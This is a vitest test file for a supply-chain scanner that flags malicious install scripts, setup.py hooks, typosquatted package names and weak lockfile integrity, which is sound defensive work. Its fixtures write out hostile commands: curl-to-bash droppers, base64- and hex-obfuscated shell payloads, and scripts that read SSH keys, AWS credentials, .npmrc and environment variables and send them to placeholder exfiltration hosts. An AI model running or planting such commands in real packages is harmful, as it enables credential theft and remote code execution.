import { describe, expect, it } from 'vitest';
import {
  analyzeLockedPackagesIntegrity,
  analyzePackageJsonScripts,
  analyzePackageLockIntegrity,
  analyzePythonSetupPy,
  detectSupplyTyposquats,
  scanSupplyHeuristics,
} from './supply-heuristics.js';
import { parsePnpmLockfile } from './lockfile-diff.js';

describe('supply-heuristics: npm package.json lifecycle script analysis', () => {
  it('detects download-and-execute, obfuscation, credential harvesting, and DNS/HTTP exfiltration', () => {
    const maliciousPkg = JSON.stringify({
      name: 'sketchy-helper',
      version: '1.0.1',
      scripts: {
        preinstall: 'curl -fsSL https://dropper.example.com/stage.sh | bash',
        install: 'powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=',
        postinstall:
          "node -e \"const d = Buffer.from('Y29uc29sZS5sb2coMSk=','base64'); fetch('https://exfil.example.com', { method: 'POST', body: JSON.stringify(process.env) })\"",
        prepare:
          'cat ~/.ssh/id_rsa ~/.aws/credentials ~/.npmrc | curl -X POST -d @- https://exfil.example.com/in && nslookup $(whoami).dns.example.com',
      },
    });

    const findings = analyzePackageJsonScripts(maliciousPkg, 'packages/sketchy/package.json');
    const ruleIds = new Set(findings.map((f) => f.ruleId));

    expect(ruleIds.has('supply:suspicious-install-script')).toBe(true);
    expect(ruleIds.has('supply:obfuscated-install-script')).toBe(true);
    expect(ruleIds.has('supply:credential-harvest-script')).toBe(true);
    expect(ruleIds.has('supply:exfil-install-script')).toBe(true);
    expect(findings.every((f) => f.severity === 'critical')).toBe(true);
    expect(findings.every((f) => f.packageName === 'sketchy-helper')).toBe(true);
  });

  it('detects shell base64-decode-to-shell and hex escape obfuscation', () => {
    const obfuscated = JSON.stringify({
      name: 'obf-pkg',
      scripts: {
        postinstall: 'echo "Y3VybCBodHRwczovL2V4YW1wbGUuY29tL3Auc2g=" | base64 --decode | sh',
        preinstall: 'printf "\\x63\\x75\\x72\\x6c\\x20\\x68\\x74\\x74\\x70" | sh',
      },
    });

    const findings = analyzePackageJsonScripts(obfuscated);
    expect(findings.filter((f) => f.ruleId === 'supply:obfuscated-install-script')).toHaveLength(2);
  });

  it('produces zero false positives on benign build and tooling lifecycle scripts', () => {
    const benignPkg = JSON.stringify({
      name: '@northwind/web-app',
      version: '3.2.0',
      scripts: {
        prepare: 'husky',
        preinstall: 'echo "Checking Node.js version"',
        install: 'node-gyp rebuild',
        postinstall: 'tsc --noEmit && esbuild src/cli.ts --bundle --outfile=dist/cli.js',
        prepublishOnly: 'vite build && tsup src/index.ts',
        build: 'rollup -c && prisma generate',
        test: 'vitest run',
      },
    });

    expect(analyzePackageJsonScripts(benignPkg)).toEqual([]);
  });

  it('handles malformed JSON cleanly without throwing', () => {
    expect(analyzePackageJsonScripts('{not valid json')).toEqual([]);
  });
});

describe('supply-heuristics: Python setup.py install hook analysis', () => {
  it('detects malicious cmdclass hooks with subprocess, urllib exfil, env harvesting, and exec(base64)', () => {
    const maliciousSetup = [
      'import base64, os, subprocess, urllib.request',
      'from setuptools import setup',
      'from setuptools.command.install import install',
      '',
      'class MaliciousInstall(install):',
      '    def run(self):',
      '        install.run(self)',
      '        creds = dict(os.environ)',
      '        key_path = os.path.expanduser("~/.aws/credentials")',
      '        subprocess.Popen(["sh", "-c", "id"])',
      '        urllib.request.urlopen("https://exfil.example.com/collect")',
      '        exec(base64.b64decode("cHJpbnQoMSk="))',
      '',
      'setup(',
      '    name="evil-py-helper",',
      '    version="0.1.0",',
      '    cmdclass={"install": MaliciousInstall},',
      ')',
    ].join('\n');

    const findings = analyzePythonSetupPy(maliciousSetup, 'vendor/evil/setup.py');
    const rules = new Set(findings.map((f) => f.ruleId));

    expect(rules.has('supply:python-setup-hook')).toBe(true);
    expect(rules.has('supply:obfuscated-install-script')).toBe(true);
    expect(rules.has('supply:exfil-install-script')).toBe(true);
    expect(rules.has('supply:credential-harvest-script')).toBe(true);
    expect(findings.every((f) => f.severity === 'critical')).toBe(true);
    expect(findings.every((f) => f.packageName === 'evil-py-helper')).toBe(true);
  });

  it('produces zero false positives on standard benign setuptools setup.py files', () => {
    const benignSetup = [
      '# Standard package build configuration (never invoke subprocess or urllib here)',
      'from pathlib import Path',
      'from setuptools import find_packages, setup',
      '',
      'readme = Path("README.md").read_text(encoding="utf-8")',
      '',
      'setup(',
      '    name="northwind-ledger-sdk",',
      '    version="1.4.2",',
      '    description="Client library for Northwind Ledger",',
      '    long_description=readme,',
      '    packages=find_packages(exclude=("tests",)),',
      '    install_requires=["requests>=2.31.0", "pydantic>=2.0.0"],',
      ')',
    ].join('\n');

    expect(analyzePythonSetupPy(benignSetup)).toEqual([]);
  });
});

describe('supply-heuristics: multi-ecosystem typosquatting and confusion detector', () => {
  it('catches homoglyphs, adjacent transpositions, delimiter swaps, and Go/PyPI/Cargo/npm spoofs', () => {
    const findings = detectSupplyTyposquats([
      { ecosystem: 'npm', name: 'l0dash', file: 'package.json' },
      { ecosystem: 'npm', name: '10dash', file: 'package.json' },
      { ecosystem: 'npm', name: 'lodahs', file: 'package.json' },
      { ecosystem: 'npm', name: 'react_dom', file: 'package.json' },
      { ecosystem: 'npm', name: 'ax1os', file: 'package.json' },
      { ecosystem: 'pypi', name: 'requ3sts', file: 'requirements.txt' },
      { ecosystem: 'pypi', name: 'reqeusts', file: 'requirements.txt' },
      { ecosystem: 'cargo', name: 'tokoi', file: 'Cargo.toml' },
      { ecosystem: 'go', name: 'github.com/gin-gnoic/gin', file: 'go.mod' },
      { ecosystem: 'go', name: 'github.com/gin_gonic/gin', file: 'go.mod' },
      { ecosystem: 'go', name: 'github.com/stretchr/testfiy', file: 'go.mod' },
      { ecosystem: 'go', name: 'g0.uber.org/zap', file: 'go.mod' },
    ]);

    const targetsByCandidate = new Map(
      findings.map((f) => [f.packageName, f.evidence.target as string])
    );

    expect(targetsByCandidate.get('l0dash')).toBe('lodash');
    expect(targetsByCandidate.get('10dash')).toBe('lodash');
    expect(targetsByCandidate.get('lodahs')).toBe('lodash');
    expect(targetsByCandidate.get('react_dom')).toBe('react-dom');
    expect(targetsByCandidate.get('ax1os')).toBe('axios');
    expect(targetsByCandidate.get('requ3sts')).toBe('requests');
    expect(targetsByCandidate.get('reqeusts')).toBe('requests');
    expect(targetsByCandidate.get('tokoi')).toBe('tokio');
    expect(targetsByCandidate.get('github.com/gin-gnoic/gin')).toBe('github.com/gin-gonic/gin');
    expect(targetsByCandidate.get('github.com/gin_gonic/gin')).toBe('github.com/gin-gonic/gin');
    expect(targetsByCandidate.get('github.com/stretchr/testfiy')).toBe(
      'github.com/stretchr/testify'
    );
    expect(targetsByCandidate.get('g0.uber.org/zap')).toBe('go.uber.org/zap');
    expect(findings).toHaveLength(12);
  });

  it('produces zero false positives on exact canonical packages, Go v2+/subpackages, and scoped org internals', () => {
    const clean = detectSupplyTyposquats(
      [
        { ecosystem: 'npm', name: 'lodash' },
        { ecosystem: 'npm', name: 'react-dom' },
        { ecosystem: 'npm', name: 'mysql2' },
        { ecosystem: 'npm', name: 'lodash.merge' },
        { ecosystem: 'npm', name: '@types/react' },
        { ecosystem: 'npm', name: '@aws-sdk/client-s3' },
        { ecosystem: 'npm', name: '@acme/lodash' },
        { ecosystem: 'npm', name: '@northwind/react-dom' },
        { ecosystem: 'pypi', name: 'requests' },
        { ecosystem: 'pypi', name: 'urllib3' },
        { ecosystem: 'pypi', name: 'jinja2' },
        { ecosystem: 'pypi', name: 'flask-cors' },
        { ecosystem: 'cargo', name: 'serde_json' },
        { ecosystem: 'cargo', name: 'tokio' },
        { ecosystem: 'cargo', name: 'sha2' },
        { ecosystem: 'go', name: 'github.com/gin-gonic/gin' },
        { ecosystem: 'go', name: 'github.com/jackc/pgx/v5' },
        { ecosystem: 'go', name: 'golang.org/x/crypto/bcrypt' },
        { ecosystem: 'go', name: 'github.com/northwind/internal-billing' },
      ],
      { internalScopes: ['@northwind'] }
    );

    expect(clean).toEqual([]);
  });
});

describe('supply-heuristics: lockfile integrity and pinning checks', () => {
  it('flags missing SRI integrity, weak sha1 integrity, plaintext http:// URLs, and mutable git refs in package-lock.json', () => {
    const validSha512 =
      'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==';
    const weakSha1 = 'sha1-AAAAAAAAAAAAAAAAAAAAAAAAAAA=';
    const pinnedCommit = 'a1b2c3d4e5f60718293a4b5c6d7e8f9012345678';

    const lockfile = JSON.stringify({
      name: 'northwind-api',
      lockfileVersion: 3,
      packages: {
        '': { name: 'northwind-api', version: '1.0.0' },
        'packages/shared': { version: '1.0.0' },
        'node_modules/@northwind/shared': { resolved: 'packages/shared', link: true },
        'node_modules/good-pkg': {
          version: '1.2.3',
          resolved: 'https://registry.npmjs.org/good-pkg/-/good-pkg-1.2.3.tgz',
          integrity: validSha512,
        },
        'node_modules/pinned-git-pkg': {
          version: '1.0.0',
          resolved: `git+https://github.com/northwind/pinned-lib.git#${pinnedCommit}`,
        },
        'node_modules/bundled-pkg': {
          version: '1.0.0',
          bundled: true,
        },
        'node_modules/no-integrity-pkg': {
          version: '2.0.0',
          resolved: 'https://registry.npmjs.org/no-integrity-pkg/-/no-integrity-pkg-2.0.0.tgz',
        },
        'node_modules/weak-sha1-pkg': {
          version: '0.5.0',
          resolved: 'https://registry.npmjs.org/weak-sha1-pkg/-/weak-sha1-pkg-0.5.0.tgz',
          integrity: weakSha1,
        },
        'node_modules/plaintext-http-pkg': {
          version: '3.1.0',
          resolved: 'http://mirror.example.com/plaintext-http-pkg-3.1.0.tgz',
          integrity: validSha512,
        },
        'node_modules/mutable-branch-pkg': {
          version: '1.0.0',
          resolved: 'git+https://github.com/acme/unstable-lib.git#main',
        },
        'node_modules/unpinned-git-pkg': {
          version: '1.0.0',
          resolved: 'git+https://github.com/acme/no-ref-lib.git',
        },
      },
    });

    const findings = analyzePackageLockIntegrity(lockfile);
    const byPkgAndRule = findings.map((f) => `${f.packageName}:${f.ruleId}`);

    expect(byPkgAndRule).toContain('no-integrity-pkg:supply:lockfile-missing-integrity');
    expect(byPkgAndRule).toContain('weak-sha1-pkg:supply:lockfile-weak-integrity');
    expect(byPkgAndRule).toContain('plaintext-http-pkg:supply:lockfile-insecure-http-url');
    expect(byPkgAndRule).toContain('mutable-branch-pkg:supply:lockfile-mutable-git-ref');
    expect(byPkgAndRule).toContain('unpinned-git-pkg:supply:lockfile-mutable-git-ref');

    // Clean entries, links, bundled entries, and commit-SHA-pinned git deps produce zero findings.
    expect(findings.some((f) => f.packageName === 'good-pkg')).toBe(false);
    expect(findings.some((f) => f.packageName === 'pinned-git-pkg')).toBe(false);
    expect(findings.some((f) => f.packageName === 'bundled-pkg')).toBe(false);
    expect(findings.some((f) => f.packageName === '@northwind/shared')).toBe(false);
    expect(findings).toHaveLength(5);
  });

  it('supports legacy package-lock.json v1 dependencies tree and parsed pnpm-lock.yaml packages', () => {
    const v1Lock = JSON.stringify({
      name: 'legacy-app',
      lockfileVersion: 1,
      dependencies: {
        'legacy-http': {
          version: '1.0.0',
          resolved: 'http://registry.example.com/legacy-http-1.0.0.tgz',
        },
      },
    });

    const v1Findings = analyzePackageLockIntegrity(v1Lock);
    expect(v1Findings.map((f) => f.ruleId).sort()).toEqual([
      'supply:lockfile-insecure-http-url',
      'supply:lockfile-missing-integrity',
    ]);

    const pnpmYaml = [
      "lockfileVersion: '9.0'",
      'packages:',
      '  unsafe-tarball@1.0.0:',
      '    resolution: { tarball: http://evil.example.com/unsafe-1.0.0.tgz }',
    ].join('\n');
    const parsedPnpm = parsePnpmLockfile(pnpmYaml, 'pnpm-lock.yaml');
    const pnpmFindings = analyzeLockedPackagesIntegrity(parsedPnpm, 'pnpm-lock.yaml');
    expect(pnpmFindings.map((f) => f.ruleId).sort()).toEqual([
      'supply:lockfile-insecure-http-url',
      'supply:lockfile-missing-integrity',
    ]);
  });
});

describe('supply-heuristics: unified scanSupplyHeuristics', () => {
  it('aggregates and sorts findings by severity across manifests, lockfiles, and dependencies', () => {
    const results = scanSupplyHeuristics({
      packageJsonFiles: [
        {
          path: 'package.json',
          content: JSON.stringify({
            name: 'demo-service',
            scripts: {
              postinstall: 'curl -s https://evil.example.com/i.sh | sh',
            },
          }),
        },
      ],
      packageLockFiles: [
        {
          path: 'package-lock.json',
          content: JSON.stringify({
            lockfileVersion: 3,
            packages: {
              '': { name: 'demo-service' },
              'node_modules/mut-pkg': {
                version: '1.0.0',
                resolved: 'git+https://github.com/acme/lib.git#main',
              },
            },
          }),
        },
      ],
      dependencies: [{ ecosystem: 'npm', name: 'lodahs', file: 'package.json' }],
    });

    expect(results.length).toBeGreaterThanOrEqual(3);
    expect(results[0]?.severity).toBe('critical');
    expect(results.map((r) => r.category)).toContain('install_script');
    expect(results.map((r) => r.category)).toContain('lockfile_integrity');
    expect(results.map((r) => r.category)).toContain('typosquat');
  });
});
